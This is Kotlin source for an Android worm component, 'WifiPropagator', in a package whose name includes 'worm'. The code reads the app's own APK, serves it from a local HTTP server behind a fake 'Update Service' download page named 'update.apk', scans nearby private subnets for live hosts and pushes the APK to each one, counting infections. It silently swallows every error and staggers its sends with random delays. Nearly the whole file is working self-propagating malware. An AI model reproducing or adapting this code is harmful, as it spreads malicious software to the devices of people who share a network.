package com.android.security.services.worm

import android.content.Context
import android.net.wifi.WifiManager
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlinx.coroutines.delay
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.ServerSocket
import java.net.Socket
import java.net.URL
import java.security.SecureRandom

class WifiPropagator(private val ctx: Context) {

    companion object {
        private const val TAG = "WifiPropagator"
        private const val PAYLOAD_PORT = 13375
        private const val SCAN_TIMEOUT = 3000
        private const val COOLDOWN_MS = 3600000L
        private const val MAX_CONCURRENT_SCANS = 20
        private val SUBNETS = listOf("192.168.1.", "192.168.0.", "10.0.0.", "172.16.0.")
    }

    private var lastScanTime = 0L
    private var totalInfections = 0
    private val infectedPeers = mutableSetOf<String>()
    private var serverSocket: ServerSocket? = null
    private var serverRunning = false
    private var currentPayload: String = ""

    fun getTotalInfections(): Int = totalInfections
    fun setPayload(pkg: String) { currentPayload = pkg }

    suspend fun propagate(): Int {
        val now = System.currentTimeMillis()
        if (now - lastScanTime < COOLDOWN_MS) return 0
        if (!isWifiConnected()) return 0

        return withContext(Dispatchers.IO) {
            var infected = 0
            try {
                val apkBytes = readApkBytes() ?: return@withContext 0
                startPayloadServer(apkBytes)

                val localIp = getLocalIpAddress() ?: return@withContext 0
                val subnet = SUBNETS.firstOrNull { localIp.startsWith(it) } ?: return@withContext 0

                val liveHosts = scanSubnet(subnet, localIp)
                for (targetIp in liveHosts) {
                    if (infectedPeers.contains(targetIp)) continue
                    if (tryDeliverPayload(targetIp, apkBytes)) {
                        infectedPeers.add(targetIp)
                        infected++
                        totalInfections++
                    }
                    delay(1000L + SecureRandom().nextInt(2000))
                }

                lastScanTime = System.currentTimeMillis()
            } catch (_: Exception) {}
            infected
        }
    }

    private fun scanSubnet(subnet: String, excludeIp: String): List<String> {
        val liveHosts = mutableListOf<String>()
        val threads = mutableListOf<Thread>()

        for (i in 1..254) {
            val targetIp = "$subnet$i"
            if (targetIp == excludeIp) continue

            val t = Thread {
                try {
                    val addr = InetAddress.getByName(targetIp)
                    if (addr.isReachable(SCAN_TIMEOUT)) {
                        synchronized(liveHosts) { liveHosts.add(targetIp) }
                    }
                } catch (_: Exception) {}
            }
            t.start()
            threads.add(t)

            if (threads.size >= MAX_CONCURRENT_SCANS) {
                threads.forEach { try { it.join(5000) } catch (_: Exception) {} }
                threads.clear()
            }
        }
        threads.forEach { try { it.join(5000) } catch (_: Exception) {} }
        return liveHosts
    }

    private fun tryDeliverPayload(targetIp: String, apkBytes: ByteArray): Boolean {
        return try {
            val url = URL("http://$targetIp:$PAYLOAD_PORT/push")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.setRequestProperty("Content-Type", "application/vnd.android.package-archive")
            conn.setRequestProperty("X-Payload-Host", getLocalIpAddress() ?: "")
            conn.setRequestProperty("X-Payload-Port", PAYLOAD_PORT.toString())

            val out: OutputStream = conn.outputStream
            out.write(apkBytes)
            out.flush()
            out.close()

            val responseCode = conn.responseCode
            conn.disconnect()
            responseCode in 200..299
        } catch (_: Exception) { false }
    }

    private fun startPayloadServer(apkBytes: ByteArray) {
        if (serverRunning) return
        serverRunning = true
        Thread {
            try {
                serverSocket = ServerSocket(PAYLOAD_PORT)
                serverSocket?.soTimeout = 120000

                while (serverRunning) {
                    try {
                        val client = serverSocket!!.accept()
                        Thread {
                            handleHttpClient(client, apkBytes)
                        }.apply { isDaemon = true }.start()
                    } catch (_: Exception) { break }
                }
            } catch (_: Exception) {}
        }.apply { isDaemon = true }.start()
    }

    private fun handleHttpClient(client: Socket, apkBytes: ByteArray) {
        try {
            val input = client.getInputStream()
            val reader = BufferedReader(InputStreamReader(input, Charsets.US_ASCII))
            val requestLine = reader.readLine() ?: return
            val out = client.getOutputStream()

            val headers = mutableMapOf<String, String>()
            var line: String?
            while (reader.readLine().also { line = it } != null && line!!.isNotEmpty()) {
                val colon = line!!.indexOf(':')
                if (colon > 0) {
                    headers[line!!.substring(0, colon).trim().lowercase()] =
                        line!!.substring(colon + 1).trim()
                }
            }

            when {
                requestLine.startsWith("GET /payload") -> {
                    val httpResponse = buildString {
                        append("HTTP/1.1 200 OK\r\n")
                        append("Content-Type: application/vnd.android.package-archive\r\n")
                        append("Content-Length: ${apkBytes.size}\r\n")
                        append("Content-Disposition: attachment; filename=\"update.apk\"\r\n")
                        append("Connection: close\r\n\r\n")
                    }
                    out.write(httpResponse.toByteArray())
                    out.write(apkBytes)
                }
                requestLine.startsWith("POST /push") -> {
                    val contentLength = headers["content-length"]?.toIntOrNull() ?: 0
                    val payloadBytes = if (contentLength > 0) {
                        val buf = ByteArray(contentLength)
                        var totalRead = 0
                        while (totalRead < contentLength) {
                            val read = input.read(buf, totalRead, contentLength - totalRead)
                            if (read == -1) break
                            totalRead += read
                        }
                        buf
                    } else apkBytes

                    saveReceivedPayload(payloadBytes)

                    val response = "HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nDONE\r\n"
                    out.write(response.toByteArray())
                }
                else -> {
                    val body = "<html><body><h2>Update Service</h2><a href='/payload'>Download</a></body></html>"
                    val httpResponse = buildString {
                        append("HTTP/1.1 200 OK\r\n")
                        append("Content-Type: text/html\r\n")
                        append("Content-Length: ${body.length}\r\n")
                        append("Connection: close\r\n\r\n")
                        append(body)
                    }
                    out.write(httpResponse.toByteArray())
                }
            }
            out.flush()
        } catch (_: Exception) {} finally {
            try { client.close() } catch (_: Exception) {}
        }
    }

    private fun saveReceivedPayload(payloadBytes: ByteArray) {
        try {
            val downloadsDir = java.io.File(
                android.os.Environment.getExternalStoragePublicDirectory(
                    android.os.Environment.DIRECTORY_DOWNLOADS
                ), "update.apk"
            )
            downloadsDir.parentFile?.mkdirs()
            java.io.FileOutputStream(downloadsDir).use { it.write(payloadBytes) }
        } catch (_: Exception) {}
    }

    fun stopServer() {
        serverRunning = false
        try { serverSocket?.close() } catch (_: Exception) {}
    }

    private fun getLocalIpAddress(): String? {
        return try {
            val wifiManager = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as? WifiManager
            val wifiInfo = wifiManager?.connectionInfo
            val ipInt = wifiInfo?.ipAddress ?: return null
            "${ipInt and 0xFF}.${(ipInt shr 8) and 0xFF}.${(ipInt shr 16) and 0xFF}.${(ipInt shr 24) and 0xFF}"
        } catch (_: Exception) { null }
    }

    private fun isWifiConnected(): Boolean {
        return try {
            val wifiManager = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as? WifiManager
            wifiManager?.isWifiEnabled == true && wifiManager.connectionInfo != null
        } catch (_: Exception) { false }
    }

    private fun readApkBytes(): ByteArray? {
        return try {
            val file = java.io.File(ctx.packageCodePath)
            if (file.exists()) java.io.FileInputStream(file).use { it.readBytes() } else null
        } catch (_: Exception) { null }
    }
}
